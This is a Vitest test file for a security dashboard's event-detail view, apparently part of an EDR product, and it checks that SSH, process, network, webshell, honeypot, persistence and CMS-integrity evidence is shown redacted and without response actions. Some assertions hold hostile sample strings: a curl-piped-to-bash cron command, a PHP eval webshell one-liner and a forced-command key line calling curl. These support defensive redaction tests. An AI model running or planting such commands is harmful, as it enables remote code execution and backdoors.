import { beforeEach, describe, expect, it, vi } from 'vitest'
import { flushPromises, mount, RouterLinkStub } from '@vue/test-utils'
import EventDetailView from './EventDetailView.vue'
import {
  getEvent,
  getCMSCoreIntegrityEventEvidence,
  getCMSDBAuditEventEvidence,
  getWordPressIntegrityEventEvidence,
  getEyouCMSIntegrityEventEvidence,
  getSecurityBaselineEventEvidence,
  getSiteIsolationEventEvidence,
  getPrivilegeSurfaceEventEvidence,
  getInventorySnapshotEventEvidence,
  getFIMEventEvidence,
  getHoneypotEventEvidence,
  getNetworkEventEvidence,
  getPersistenceEventEvidence,
  getProcessEventEvidence,
  getSSHEventEvidence,
  getSSHResidencyEventEvidence,
  getWebLogEventEvidence,
  getWebShellEventEvidence,
} from '@/api'
import type { EventAsset, SSHAuthMethod } from '@/api'

vi.mock('@/api', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@/api')>()
  return {
    ...actual,
    getEvent: vi.fn(),
    getCMSCoreIntegrityEventEvidence: vi.fn(),
    getCMSDBAuditEventEvidence: vi.fn(),
    getWordPressIntegrityEventEvidence: vi.fn(),
    getEyouCMSIntegrityEventEvidence: vi.fn(),
    getSecurityBaselineEventEvidence: vi.fn(),
    getSiteIsolationEventEvidence: vi.fn(),
    getPrivilegeSurfaceEventEvidence: vi.fn(),
    getInventorySnapshotEventEvidence: vi.fn(),
    getFIMEventEvidence: vi.fn(),
    getHoneypotEventEvidence: vi.fn(),
    getSSHEventEvidence: vi.fn(),
    getProcessEventEvidence: vi.fn(),
    getSSHResidencyEventEvidence: vi.fn(),
    getNetworkEventEvidence: vi.fn(),
    getPersistenceEventEvidence: vi.fn(),
    getWebLogEventEvidence: vi.fn(),
    getWebShellEventEvidence: vi.fn(),
  }
})
vi.mock('vue-router', async (importOriginal) => {
  const actual = await importOriginal<typeof import('vue-router')>()
  return {
    ...actual,
    useRoute: () => ({ params: { id: '42' }, query: { at: '2026-08-22T09:00:00.123Z' } }),
  }
})

const getEventMock = vi.mocked(getEvent)
const getCMSCoreIntegrityEventEvidenceMock = vi.mocked(getCMSCoreIntegrityEventEvidence)
const getCMSDBAuditEventEvidenceMock = vi.mocked(getCMSDBAuditEventEvidence)
const getWordPressIntegrityEventEvidenceMock = vi.mocked(getWordPressIntegrityEventEvidence)
const getEyouCMSIntegrityEventEvidenceMock = vi.mocked(getEyouCMSIntegrityEventEvidence)
const getSecurityBaselineEventEvidenceMock = vi.mocked(getSecurityBaselineEventEvidence)
const getSiteIsolationEventEvidenceMock = vi.mocked(getSiteIsolationEventEvidence)
const getPrivilegeSurfaceEventEvidenceMock = vi.mocked(getPrivilegeSurfaceEventEvidence)
const getInventorySnapshotEventEvidenceMock = vi.mocked(getInventorySnapshotEventEvidence)
const getFIMEventEvidenceMock = vi.mocked(getFIMEventEvidence)
const getHoneypotEventEvidenceMock = vi.mocked(getHoneypotEventEvidence)
const getSSHEventEvidenceMock = vi.mocked(getSSHEventEvidence)
const getProcessEventEvidenceMock = vi.mocked(getProcessEventEvidence)
const getSSHResidencyEventEvidenceMock = vi.mocked(getSSHResidencyEventEvidence)
const getNetworkEventEvidenceMock = vi.mocked(getNetworkEventEvidence)
const getPersistenceEventEvidenceMock = vi.mocked(getPersistenceEventEvidence)
const getWebLogEventEvidenceMock = vi.mocked(getWebLogEventEvidence)
const getWebShellEventEvidenceMock = vi.mocked(getWebShellEventEvidence)

function sampleEvent(): EventAsset {
  return {
    id: '42',
    server_id: '20000000-0000-4000-8000-000000000001',
    hostname: 'edge-web-01',
    site_id: '30000000-0000-4000-8000-000000000001',
    site_domain: 'shop.example.com',
    type: 'other',
    severity: 'high',
    score: 88,
    title: '可疑进程谱系',
    created_at: '2026-08-22T09:00:00.123Z',
  }
}

describe('EventDetailView', () => {
  beforeEach(() => {
    getEventMock.mockReset()
    getEventMock.mockResolvedValue(sampleEvent())
    getCMSCoreIntegrityEventEvidenceMock.mockReset()
    getCMSDBAuditEventEvidenceMock.mockReset()
    getWordPressIntegrityEventEvidenceMock.mockReset()
    getEyouCMSIntegrityEventEvidenceMock.mockReset()
    getSecurityBaselineEventEvidenceMock.mockReset()
    getSiteIsolationEventEvidenceMock.mockReset()
    getPrivilegeSurfaceEventEvidenceMock.mockReset()
    getInventorySnapshotEventEvidenceMock.mockReset()
    getSSHEventEvidenceMock.mockReset()
    getProcessEventEvidenceMock.mockReset()
    getSSHResidencyEventEvidenceMock.mockReset()
    getNetworkEventEvidenceMock.mockReset()
    getPersistenceEventEvidenceMock.mockReset()
    getFIMEventEvidenceMock.mockReset()
    getHoneypotEventEvidenceMock.mockReset()
    getWebLogEventEvidenceMock.mockReset()
    getWebShellEventEvidenceMock.mockReset()
  })

  it('reads the exact partition identity and renders safe provenance only', async () => {
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getEventMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('可疑进程谱系')
    expect(wrapper.text()).toContain('edge-web-01')
    expect(wrapper.text()).toContain('shop.example.com')
    expect(wrapper.text()).toContain('专项字段只经类型白名单开放')
    expect(wrapper.text()).not.toContain('trace-secret')
    expect(getSSHEventEvidenceMock).not.toHaveBeenCalled()
    expect(getProcessEventEvidenceMock).not.toHaveBeenCalled()
    expect(getSSHResidencyEventEvidenceMock).not.toHaveBeenCalled()
    expect(getCMSCoreIntegrityEventEvidenceMock).not.toHaveBeenCalled()
    expect(getCMSDBAuditEventEvidenceMock).not.toHaveBeenCalled()
    expect(getWordPressIntegrityEventEvidenceMock).not.toHaveBeenCalled()
    expect(getEyouCMSIntegrityEventEvidenceMock).not.toHaveBeenCalled()
    expect(getSecurityBaselineEventEvidenceMock).not.toHaveBeenCalled()
    expect(getSiteIsolationEventEvidenceMock).not.toHaveBeenCalled()
    expect(getPrivilegeSurfaceEventEvidenceMock).not.toHaveBeenCalled()
    expect(getInventorySnapshotEventEvidenceMock).not.toHaveBeenCalled()
    expect(getNetworkEventEvidenceMock).not.toHaveBeenCalled()
    expect(getPersistenceEventEvidenceMock).not.toHaveBeenCalled()
    expect(getFIMEventEvidenceMock).not.toHaveBeenCalled()
    expect(getHoneypotEventEvidenceMock).not.toHaveBeenCalled()
    expect(getWebLogEventEvidenceMock).not.toHaveBeenCalled()
    expect(getWebShellEventEvidenceMock).not.toHaveBeenCalled()
    const links = wrapper.findAllComponents(RouterLinkStub)
    expect(
      links.some((link) => link.props('to') === '/servers/20000000-0000-4000-8000-000000000001'),
    ).toBe(true)
    expect(
      links.some((link) => link.props('to') === '/sites/30000000-0000-4000-8000-000000000001'),
    ).toBe(true)
  })

  it('loads the accepted-login whitelist without inventing a username', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'ssh',
      severity: 'info',
      score: 10,
      title: 'SSH login accepted',
    })
    getSSHEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'accepted_login',
      source_ip: '45.9.148.99',
      method: 'publickey',
      source_port: 55222,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getSSHEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('SSH 专项证据')
    expect(wrapper.text()).toContain('45.9.148.99')
    expect(wrapper.text()).toContain('公钥')
    expect(wrapper.text()).toContain('当前采集写面未持久化用户名')
    expect(wrapper.text()).not.toContain('root')
  })

  it('labels brute-force counters and trigger-sample semantics precisely', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'ssh',
      severity: 'high',
      score: 85,
      title: 'SSH brute-force detected',
    })
    getSSHEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'brute_force',
      source_ip: '10.0.0.8',
      fail_count: 10,
      window_seconds: 300,
      invalid_user: false,
      recommendation: 'block_ip',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('阈值计数')
    expect(wrapper.text()).toContain('触发样本')
    expect(wrapper.text()).toContain('并非窗口内精确失败总数')
    expect(wrapper.text()).toContain('不会由本读面自动外发、查询情报或执行封禁')
    expect(wrapper.find('button').text()).toBe('刷新')
  })

  it('renders a typed process snapshot without exposing argv or making the path actionable', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'process',
      severity: 'critical',
      score: 95,
      title: 'Reverse shell detected',
    })
    getProcessEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      rule: 'reverse_shell',
      attack_type: 'reverse_shell',
      process_name: 'bash',
      pid: 4242,
      ppid: 7,
      parent_process_name: 'sshd',
      uid: 1000,
      executable_path: '/usr/bin/bash',
      state: 'S',
      has_cmdline: true,
      executable_deleted: false,
      rss_kb: '4096',
      evidence: 'reverse-shell command pattern matched',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getProcessEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getSSHEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('进程专项证据')
    expect(wrapper.text()).toContain('反弹 Shell')
    expect(wrapper.text()).toContain('PID 4242')
    expect(wrapper.text()).toContain('/usr/bin/bash')
    expect(wrapper.text()).toContain('状态与 RSS 不是当前值')
    expect(wrapper.text()).toContain('不会读取或推断 argv')
    expect(wrapper.text()).not.toContain('CMDLINE_SECRET')
    expect(wrapper.find('.process-executable-row a').exists()).toBe(false)
  })

  it('renders an IPv6-safe outbound snapshot without response actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'network',
      severity: 'high',
      score: 85,
      title: 'Reverse shell network connection',
    })
    getNetworkEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'outbound_connection',
      rule: 'reverse_shell_conn',
      attack_type: 'reverse_shell',
      protocol: 'tcp6',
      local_ip: '2001:db8::10',
      local_port: 43120,
      remote_ip: '2001:db8::20',
      remote_port: 4444,
      state: 'ESTABLISHED',
      uid: 1000,
      pid: 4242,
      process_name: 'bash',
      executable_path: '/usr/bin/bash',
      evidence: 'shell/interpreter has an established outbound socket',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getNetworkEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getSSHEventEvidenceMock).not.toHaveBeenCalled()
    expect(getProcessEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('网络快照证据')
    expect(wrapper.text()).toContain('[2001:db8::10]:43120')
    expect(wrapper.text()).toContain('[2001:db8::20]:4444')
    expect(wrapper.text()).toContain('不是当前连接、完整 socket 清单、NetFlow 或 PCAP')
    expect(wrapper.text()).toContain('不会外发情报、封禁、断连、终止进程或隔离文件')
    expect(wrapper.find('.network-path a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders a listener bind without inventing a remote peer or public exposure', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'network',
      severity: 'high',
      score: 78,
      title: 'Suspicious listening port (possible backdoor)',
    })
    getNetworkEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'listening_socket',
      rule: 'backdoor_listener',
      attack_type: 'backdoor',
      protocol: 'tcp6',
      local_ip: '::',
      local_port: 31337,
      state: 'LISTEN',
      uid: 0,
      pid: 77,
      process_name: 'bash',
      executable_path: '/bin/bash',
      evidence: 'shell-like process owns a listening socket',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('绑定端点')
    expect(wrapper.text()).toContain('[::]:31337')
    expect(wrapper.text()).toContain('无远端对端')
    expect(wrapper.text()).not.toContain('远端端点')
    expect(wrapper.text()).not.toContain('公网暴露')
  })

  it('renders a zero-file FIM baseline without exposing monitored roots', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'fim',
      severity: 'info',
      score: 0,
      title: 'FIM baseline established',
    })
    getFIMEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'baseline',
      file_count: 0,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getFIMEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getNetworkEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('文件完整性证据')
    expect(wrapper.text()).toContain('0')
    expect(wrapper.text()).toContain('不代表这些文件已被证明安全')
    expect(wrapper.text()).toContain('监控根配置不会下发')
    expect(wrapper.text()).not.toContain('/www/secret-root')
  })

  it('renders deleted FIM metadata as last-known plain text without file actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'fim',
      severity: 'low',
      score: 10,
      title: 'File removed',
    })
    getFIMEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'change',
      operation: 'deleted',
      file_path: '/www/site/index.php',
      hash: 'a'.repeat(64),
      hash_skipped: false,
      sensitive: true,
      size_bytes: 128,
      mode: 0o644,
      uid: 1000,
      gid: 1000,
      inode: '18446744073709551615',
      mtime_unix: 1775000000,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('文件删除')
    expect(wrapper.text()).toContain('删除前最后已知快照')
    expect(wrapper.text()).toContain('/www/site/index.php')
    expect(wrapper.text()).toContain('0644')
    expect(wrapper.text()).toContain('18446744073709551615')
    expect(wrapper.text()).toContain('敏感后缀不等于恶意')
    expect(wrapper.find('.fim-path-row a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
    for (const action of ['下载', '恢复', '隔离', '删除文件']) {
      expect(wrapper.findAll('button').some((button) => button.text().includes(action))).toBe(false)
    }
  })

  it('renders a zero-decoy honeypot baseline without exposing configured directories', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'honeypot',
      severity: 'info',
      score: 0,
      title: 'Honeypot baseline established',
    })
    getHoneypotEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'baseline',
      decoy_count: 0,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getHoneypotEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getFIMEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('蜜罐诱饵证据')
    expect(wrapper.text()).toContain('0')
    expect(wrapper.text()).toContain('配置目录和诱饵正文不会下发')
    expect(wrapper.text()).not.toContain('/opt/secret-honeypot-root')
  })

  it('renders a deleted decoy as last-known stat metadata and exposes no file action', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'honeypot',
      severity: 'critical',
      score: 94,
      title: 'Honeypot decoy deleted',
    })
    getHoneypotEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'deleted',
      rule: 'hp_decoy_deleted',
      attack_type: 'honeypot_delete',
      decoy_kind: 'credentials',
      file_path: '/opt/security-agent/honeypot/.env',
      last_size_bytes: 512,
      last_mtime_unix: 1775000000,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('诱饵删除')
    expect(wrapper.text()).toContain('凭据诱饵')
    expect(wrapper.text()).toContain('/opt/security-agent/honeypot/.env')
    expect(wrapper.text()).toContain('删除前最后大小')
    expect(wrapper.text()).toContain('诱饵正文从未被采集器打开或读取')
    expect(wrapper.find('.honeypot-path-row a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
    for (const action of ['打开', '下载', '恢复', '隔离', '删除文件', '部署诱饵']) {
      expect(wrapper.findAll('button').some((button) => button.text().includes(action))).toBe(false)
    }
  })

  it('labels atime reads as opt-in noisy metadata rather than content proof', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'honeypot',
      severity: 'high',
      score: 78,
      title: 'Honeypot decoy read',
    })
    getHoneypotEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'read',
      rule: 'hp_decoy_read',
      attack_type: 'honeypot_read',
      decoy_kind: 'backup',
      file_path: '/opt/security-agent/honeypot/wp-config.php.bak',
      old_atime_unix: 1775000000,
      new_atime_unix: 1775000060,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('诱饵读取信号')
    expect(wrapper.text()).toContain('显式启用 atime')
    expect(wrapper.text()).toContain('备份、杀毒和 relatime')
    expect(wrapper.text()).toContain('不是攻击者身份或正文读取证明')
  })

  it('renders fixed WebShell signature metadata without PHP content or file actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'webshell',
      severity: 'high',
      score: 85,
      title: 'PHP webshell detected',
    })
    getWebShellEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'signature',
      attack_type: 'php_webshell',
      file_path: '/var/www/html/shell.php',
      rule_ids: ['eval_user_input', 'eval_call'],
      obfuscated: true,
      decoded_layers: 1,
      scanned_bytes: 2048,
      match_count: 2,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getWebShellEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getHoneypotEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('WebShell 分类器证据')
    expect(wrapper.text()).toContain('固定签名命中')
    expect(wrapper.text()).toContain('eval_user_input')
    expect(wrapper.text()).toContain('/var/www/html/shell.php')
    expect(wrapper.text()).toContain('不是文件总大小')
    expect(wrapper.text()).toContain('并非完整文件扫描、当前文件状态或代码执行证明')
    expect(wrapper.find('.webshell-path-row a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
    expect(wrapper.text()).not.toContain('<?php eval($_POST[x]); ?>')
    for (const action of ['打开', '下载', '隔离', '删除文件']) {
      expect(wrapper.findAll('button').some((button) => button.text().includes(action))).toBe(false)
    }
  })

  it('labels obfuscation-only WebShell evidence as a non-confirmatory static signal', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'webshell',
      severity: 'medium',
      score: 40,
      title: 'Suspicious PHP content',
    })
    getWebShellEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      kind: 'obfuscation_only',
      attack_type: 'php_webshell',
      file_path: '/var/www/html/packed.php',
      rule_ids: [],
      obfuscated: true,
      decoded_layers: 2,
      scanned_bytes: 4096,
      match_count: 0,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('仅混淆信号')
    expect(wrapper.text()).toContain('无固定签名命中')
    expect(wrapper.text()).toContain('“仅混淆”也不等同于恶意确认')
    expect(wrapper.text()).not.toContain('eval_user_input')
  })

  it('renders typed WebLog evidence without request target material or response actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'weblog',
      severity: 'high',
      score: 88,
      title: 'Web attack: sqli',
    })
    getWebLogEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      attack_type: 'sqli',
      matched: ['sqli', 'xss'],
      source_ip: '45.9.148.99',
      method: 'GET',
      status: 403,
      response_bytes: 512,
      log_time: '2026-08-22T08:59:58Z',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getWebLogEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(getWebShellEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.text()).toContain('Web 请求攻击证据')
    expect(wrapper.text()).toContain('SQL 注入特征')
    expect(wrapper.text()).toContain('45.9.148.99')
    expect(wrapper.text()).toContain('512')
    expect(wrapper.text()).toContain('单条安全相关访问日志样本')
    expect(wrapper.text()).toContain('不证明攻击载荷已成功执行')
    expect(wrapper.text()).not.toContain('/search?id=RAW_QUERY_SECRET')
    expect(wrapper.text()).not.toContain('RAW_UA_SECRET')
    expect(wrapper.find('.weblog-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
    for (const action of ['跳转', '重放', '封禁 IP', '发送请求']) {
      expect(wrapper.findAll('button').some((button) => button.text().includes(action))).toBe(false)
    }
  })

  it('labels a WebLog scan as one sample and handles absent source log time', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'weblog',
      severity: 'low',
      score: 35,
      title: 'Web attack: scan',
    })
    getWebLogEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      attack_type: 'scan',
      matched: ['scan'],
      source_ip: '45.9.148.99',
      method: 'HEAD',
      status: 404,
      response_bytes: 0,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('敏感路径 / 扫描器探测')
    expect(wrapper.text()).toContain('未提供')
    expect(wrapper.text()).toContain('不是请求速率聚合')
    expect(wrapper.text()).toContain('不证明攻击载荷已成功执行')
  })

  it('renders a persistence schedule mechanism without command or response actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'critical',
      score: 92,
      title: 'Scheduled cron job runs a malicious command',
    })
    getPersistenceEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'schedule',
      rule: 'cron_command',
      attack_type: 'cron_persistence',
      file_path: '/etc/cron.d/security-update',
      line_number: 7,
      signal: 'download piped into a shell',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getPersistenceEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('主机持久化机制证据')
    expect(wrapper.text()).toContain('计划任务驻留')
    expect(wrapper.text()).toContain('/etc/cron.d/security-update')
    expect(wrapper.text()).toContain('LINE 7')
    expect(wrapper.text()).toContain('download piped into a shell')
    expect(wrapper.text()).toContain('不是原始命令、URL 或 Shell 文本')
    expect(wrapper.text()).not.toContain('curl http://RAW_COMMAND_SECRET | bash')
    expect(wrapper.find('.persistence-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
    for (const action of ['打开', '编辑', '删除', '停用账户', '终止进程', '自动处置']) {
      expect(wrapper.findAll('button').some((button) => button.text().includes(action))).toBe(false)
    }
  })

  it('renders an account persistence identity without password or hash material', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'critical',
      score: 92,
      title: 'Root-equivalent account (UID 0)',
    })
    getPersistenceEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'account',
      rule: 'rogue_uid0',
      attack_type: 'rogue_account',
      file_path: '/etc/passwd',
      account: 'service-root',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('特权账户驻留')
    expect(wrapper.text()).toContain('service-root')
    expect(wrapper.text()).toContain('口令字段、哈希和 passwd/shadow 原文不进入读面')
    expect(wrapper.text()).toContain('不证明对象当前仍存在')
    expect(wrapper.text()).not.toContain('$6$RAW_PASSWORD_HASH')
  })

  it('does not call the persistence route for another integrity producer', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 82,
      title: 'WordPress core integrity mismatch',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('WordPress core integrity mismatch')
    expect(getPersistenceEventEvidenceMock).not.toHaveBeenCalled()
    expect(getSSHResidencyEventEvidenceMock).not.toHaveBeenCalled()
    expect(getCMSCoreIntegrityEventEvidenceMock).not.toHaveBeenCalled()
    expect(wrapper.find('.persistence-evidence').exists()).toBe(false)
  })

  it('renders a redacted forced-command key identity without key or command bytes', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 75,
      title: 'authorized_keys forced command runs a shell',
    })
    getSSHResidencyEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'sshkey',
      rule: 'ssh_forced_command_shell',
      attack_type: 'ssh_forced_command',
      technique: 'T1098.004',
      file_path: '/root/.ssh/authorized_keys',
      account: 'root',
      key_type: 'ssh-ed25519',
      fingerprint: 'SHA256:abcdefghijklmnopqrstuvwxyzABCDEFGH123456789',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getSSHResidencyEventEvidenceMock).toHaveBeenCalledWith('42', '2026-08-22T09:00:00.123Z')
    expect(wrapper.text()).toContain('认证驻留机制证据')
    expect(wrapper.text()).toContain('SSH 凭据驻留')
    expect(wrapper.text()).toContain('/root/.ssh/authorized_keys')
    expect(wrapper.text()).toContain('ssh-ed25519')
    expect(wrapper.text()).toContain('SHA256:abcdefghijklmnopqrstuvwxyzABCDEFGH123456789')
    expect(wrapper.text()).not.toContain('AAAAC3NzaRAW_KEY_BLOB')
    expect(wrapper.text()).not.toContain('command="curl http://RAW_COMMAND"')
    expect(wrapper.find('.ssh-residency-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders only PAM service and synthetic directive identity', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 75,
      title: 'pam_exec.so runs an external program',
    })
    getSSHResidencyEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      category: 'pam',
      rule: 'pam_exec_module',
      attack_type: 'pam_module_backdoor',
      technique: 'T1556.003',
      file_path: '/etc/pam.d/sshd',
      service: 'sshd',
      directive_fingerprint: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(wrapper.text()).toContain('PAM 认证栈驻留')
    expect(wrapper.text()).toContain('/etc/pam.d/sshd')
    expect(wrapper.text()).toContain('T1556.003')
    expect(wrapper.text()).toContain('0123456789abcdef0123456789abcdef')
    expect(wrapper.text()).toContain('不展示模块路径或参数')
    expect(wrapper.text()).not.toContain('/tmp/RAW_MODULE.so')
    expect(wrapper.text()).not.toContain('expose_authtok RAW_PASSWORD')
  })

  it('renders a truncated WordPress local-release ledger without hashes or file actions', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 82,
      title: 'WordPress core checksum mismatch',
    })
    getCMSCoreIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      product: 'wordpress',
      version: '6.8.1',
      issue: 'modified',
      rule: 'core_checksum_modified',
      category: 'core',
      attack_type: 'core_integrity',
      checksum_schema: 'sentineledr-core-checksum-v1',
      file_path: '/srv/site/wp-includes/version.php',
      truncated: true,
    })
    const wrapper = mount(EventDetailView, { global: { stubs: { RouterLink: RouterLinkStub } } })
    await flushPromises()
    expect(getCMSCoreIntegrityEventEvidenceMock).toHaveBeenCalledWith(
      '42',
      '2026-08-22T09:00:00.123Z',
    )
    expect(wrapper.text()).toContain('CMS 核心发行清单校验')
    expect(wrapper.text()).toContain('WordPress 核心发行面')
    expect(wrapper.text()).toContain('6.8.1')
    expect(wrapper.text()).toContain('发行文件内容偏移')
    expect(wrapper.text()).toContain('/srv/site/wp-includes/version.php')
    expect(wrapper.text()).toContain('结果已达 64 项上限')
    expect(wrapper.text()).not.toContain('RAW_EXPECTED_SHA256')
    expect(wrapper.text()).not.toContain('RAW_ACTUAL_SHA256')
    expect(wrapper.find('.cms-core-evidence a').exists()).toBe(false)
    expect(wrapper.findAll('button')).toHaveLength(1)
  })

  it('renders an EyouCMS release scope and states that absence is not clean proof', async () => {
    getEventMock.mockResolvedValue({
      ...sampleEvent(),
      type: 'integrity',
      severity: 'high',
      score: 82,
      title: 'EyouCMS core file missing',
    })
    getCMSCoreIntegrityEventEvidenceMock.mockResolvedValue({
      event_id: '42',
      created_at: '2026-08-22T09:00:00.123Z',
      product: 'eyoucms',
      version: '1.6.7',
      issue: 'missing',
      rule: 'ey_core_checksum_missing',
      category: 'core',
      attack_type: 'core_integrity',
      checksum_schema: 'sentineledr-core-checksum-v1',
      file_path: '/srv/eyou/core/base.php',
      truncated: false,
    })
